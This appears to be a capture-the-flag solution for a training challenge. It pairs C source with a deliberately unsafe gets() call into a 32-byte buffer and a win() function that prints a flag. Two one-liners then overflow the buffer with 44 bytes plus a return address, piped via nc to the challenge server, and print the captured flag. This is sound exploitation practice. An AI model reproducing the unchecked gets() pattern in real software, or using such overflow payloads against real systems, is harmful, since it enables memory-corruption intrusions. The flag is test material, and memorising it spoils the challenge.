
```
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/types.h>
#include "asm.h"

#define BUFSIZE 32
#define FLAGSIZE 64

void win() {
  char buf[FLAGSIZE];
  FILE *f = fopen("flag.txt","r");
  if (f == NULL) {
    printf("%s %s", "Please create 'flag.txt' in this directory with your",
                    "own debugging flag.\n");
    exit(0);
  }

  fgets(buf,FLAGSIZE,f);
  printf(buf);
}

void vuln(){
  char buf[BUFSIZE];
  gets(buf);

  printf("Okay, time to return... Fingers Crossed... Jumping to 0x%x\n", get_return_address());
}

int main(int argc, char **argv){

  setvbuf(stdout, NULL, _IONBF, 0);
  
  gid_t gid = getegid();
  setresgid(gid, gid, gid);

  puts("Please enter your string: ");
  vuln();
  return 0;
}

```

```
┌──(starkiller㉿DESKTOP-16B2JLG)-[/mnt/c/Users/Thinkpad]
└─$ printf 'AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA\xe6\x91\x04\x08\n' | nc chatelaine.cylabacademy.net 47107
Please enter your string: 
Okay, time to return... Fingers Crossed... Jumping to 0x80491e6
academy{addr3ss3s_ar3_3asy_fd13a9d2}
┌──(starkiller㉿DESKTOP-16B2JLG)-[/mnt/c/Users/Thinkpad]
└─$ python3 -c 'import sys; sys.stdout.buffer.write(b"A"*44 + b"\xe6\x91\x04\x08\n")' | nc chatelaine.cylabacademy.net 47107
Please enter your string: 
Okay, time to return... Fingers Crossed... Jumping to 0x80491e6
academy{addr3ss3s_ar3_3asy_fd13a9d2}
```
